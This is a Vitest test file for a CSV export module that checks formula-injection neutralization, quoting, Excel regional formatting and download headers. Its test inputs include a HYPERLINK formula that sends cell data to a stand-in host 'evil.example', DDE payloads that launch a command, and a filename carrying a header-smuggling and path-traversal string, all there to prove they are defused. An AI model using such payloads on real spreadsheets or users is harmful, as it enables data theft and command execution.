import { Prisma } from "@prisma/client";
import { describe, expect, it } from "vitest";
import {
  csvCell,
  csvDownloadResponse,
  csvFileName,
  csvFlavorOf,
  csvNumber,
  csvRow,
  toCsv,
} from "./csv.server";
import { excelCsvHref } from "./csv-number";

describe("csvCell formula neutralization", () => {
  it.each([
    ['=HYPERLINK("http://evil.example/?x="&A1,"Click")', `"'=HYPERLINK(""http://evil.example/?x=""&A1,""Click"")"`],
    ["+1+cmd|' /C calc'!A0", "'+1+cmd|' /C calc'!A0"],
    ["-2+3+cmd|' /C calc'!A0", "'-2+3+cmd|' /C calc'!A0"],
    ["@SUM(1+1)", "'@SUM(1+1)"],
    ["\t=1+1", "'\t=1+1"],
    ["\r=1+1", `"'\r=1+1"`],
    ["  =1+1", "'  =1+1"],
    ["＝1+1", "'＝1+1"],
    ["＠SUM(A1)", "'＠SUM(A1)"],
  ])("neutralizes %j", (input, expected) => {
    expect(csvCell(input)).toBe(expected);
  });

  it.each(["Widget", "Blue = Large", "a@b.example", "Size - XL"])(
    "leaves ordinary text %j alone",
    (input) => {
      expect(csvCell(input)).toBe(input);
    },
  );

  it.each(["-12.50", "+3", "0.0001", "-1e5", "42", ".5"])(
    "keeps numeric string %j verbatim",
    (input) => {
      expect(csvCell(input)).toBe(input);
    },
  );
});

describe("csvCell typed values", () => {
  it("emits numbers, bigints and booleans verbatim", () => {
    expect(csvCell(-4)).toBe("-4");
    expect(csvCell(12.5)).toBe("12.5");
    expect(csvCell(9007199254740993n)).toBe("9007199254740993");
    expect(csvCell(true)).toBe("true");
  });

  it("emits Prisma Decimals exactly, including negatives", () => {
    expect(csvCell(new Prisma.Decimal("-1234.5600"))).toBe("-1234.56");
    expect(csvCell(new Prisma.Decimal("0.1").plus("0.2"))).toBe("0.3");
  });

  it("emits empty fields for null, undefined and non-finite numbers", () => {
    expect(csvCell(null)).toBe("");
    expect(csvCell(undefined)).toBe("");
    expect(csvCell(Number.NaN)).toBe("");
    expect(csvCell(Number.POSITIVE_INFINITY)).toBe("");
  });

  it("emits dates as ISO-8601 UTC", () => {
    expect(csvCell(new Date("2026-11-10T12:00:00Z"))).toBe("2026-11-10T12:00:00.000Z");
    expect(csvCell(new Date("invalid"))).toBe("");
  });
});

describe("RFC 4180 quoting", () => {
  it("quotes delimiters, quotes, line breaks and edge whitespace", () => {
    expect(csvCell("a,b")).toBe('"a,b"');
    expect(csvCell('say "hi"')).toBe('"say ""hi"""');
    expect(csvCell("line1\nline2")).toBe('"line1\nline2"');
    expect(csvCell(" padded ")).toBe('" padded "');
  });

  it("builds rows and documents with CRLF line endings", () => {
    expect(csvRow(["Title", 3, null])).toBe("Title,3,");
    expect(toCsv(["Variant", "Qty"], [["=1+1", 2], ["Widget", -1]])).toBe(
      "Variant,Qty\r\n'=1+1,2\r\nWidget,-1\r\n",
    );
  });
});

describe("csvDownloadResponse", () => {
  it("serves a private, non-sniffable attachment with a sanitized filename", async () => {
    const response = csvDownloadResponse("a,b\r\n", 'report"; x=../../etc.csv');

    expect(response.headers.get("Content-Type")).toBe("text/csv; charset=utf-8");
    expect(response.headers.get("Content-Disposition")).toBe(
      'attachment; filename="report-x-..-..-etc.csv"',
    );
    expect(response.headers.get("Cache-Control")).toBe("private, no-store");
    expect(response.headers.get("X-Content-Type-Options")).toBe("nosniff");
    expect(await response.text()).toBe("a,b\r\n");
  });
});

describe("a spreadsheet's view of a download", () => {
  it("starts with a byte-order mark so accents open correctly in Excel", async () => {
    const bytes = new Uint8Array(
      await csvDownloadResponse(toCsv(["Name"], [["Café Crème"]]), "a.csv").arrayBuffer(),
    );
    expect([...bytes.slice(0, 3)]).toEqual([0xef, 0xbb, 0xbf]);
    expect(new TextDecoder("utf-8", { ignoreBOM: true }).decode(bytes)).toContain("Café Crème");
  });

  it("keeps commas, quotes and accents in one cell and defuses formulas", () => {
    const csv = toCsv(
      ["Name", "Note"],
      [
        ['Crème "brûlée", large', "=HYPERLINK(\"http://x\")"],
        ["+1 deal", "@SUM(A1)"],
        ["-3 off", "naïve"],
      ],
    );
    expect(csv).toBe(
      [
        "Name,Note",
        '"Crème ""brûlée"", large","\'=HYPERLINK(""http://x"")"',
        "'+1 deal,'@SUM(A1)",
        "'-3 off,naïve",
        "",
      ].join("\r\n"),
    );
  });
});

describe("the Excel spelling for regions with decimal commas", () => {
  it("separates fields with semicolons and writes the decimal sign as a comma", () => {
    expect(
      csvRow(
        ["Trail Shoe", 3, csvNumber("23.750"), csvNumber("-1.5")],
        "excel",
      ),
    ).toBe("Trail Shoe;3;23,750;-1,5");
  });

  it("keeps the standard spelling unchanged", () => {
    expect(csvRow(["Trail Shoe", 3, csvNumber("23.750")])).toBe(
      "Trail Shoe,3,23.750",
    );
    expect(csvRow(["a", csvNumber("1.5")], "standard")).toBe("a,1.5");
  });

  it("never rewrites text that only looks like a number", () => {
    expect(csvRow(["1.5", "00123.4", "SKU-1.5"], "excel")).toBe(
      "1.5;00123.4;SKU-1.5",
    );
  });

  it("rewrites numbers and exact decimals but not whole numbers or dates", () => {
    const date = new Date("2026-12-24T10:00:00Z");
    expect(
      csvRow(
        [12, 1234.5, new Prisma.Decimal("0.0500"), true, 9n, date, null],
        "excel",
      ),
    ).toBe("12;1234,5;0,05;true;9;2026-12-24T10:00:00.000Z;");
  });

  it("quotes a field that holds the new separator or a decimal comma", () => {
    expect(csvRow(["Wine; red", "a,b", 'say "hi"'], "excel")).toBe(
      '"Wine; red";"a,b";"say ""hi"""',
    );
  });

  it("still defuses formulas and keeps non-Latin text", () => {
    expect(csvRow(["=SUM(A1)", "寿司 Größe"], "excel")).toBe(
      "'=SUM(A1);寿司 Größe",
    );
  });

  it("writes a document with CRLF line ends and the same rows as the standard one", () => {
    const rows = [["a", csvNumber("1.25")]] as const;
    expect(toCsv(["Name", "Price"], rows, "excel")).toBe(
      "Name;Price\r\na;1,25\r\n",
    );
  });

  it("reads the choice from the address and names the file apart", () => {
    expect(csvFlavorOf(new URL("https://x.test/a?format=excel"))).toBe("excel");
    expect(csvFlavorOf(new URL("https://x.test/a?format=other"))).toBe(
      "standard",
    );
    expect(csvFlavorOf(new URL("https://x.test/a"))).toBe("standard");
    expect(csvFileName("orders-2026.csv", "excel")).toBe(
      "orders-2026-excel.csv",
    );
    expect(csvFileName("orders-2026.csv", "standard")).toBe("orders-2026.csv");
    expect(excelCsvHref("/app/x/export")).toBe("/app/x/export?format=excel");
    expect(excelCsvHref("/app/x/export?view=open")).toBe(
      "/app/x/export?view=open&format=excel",
    );
  });
});
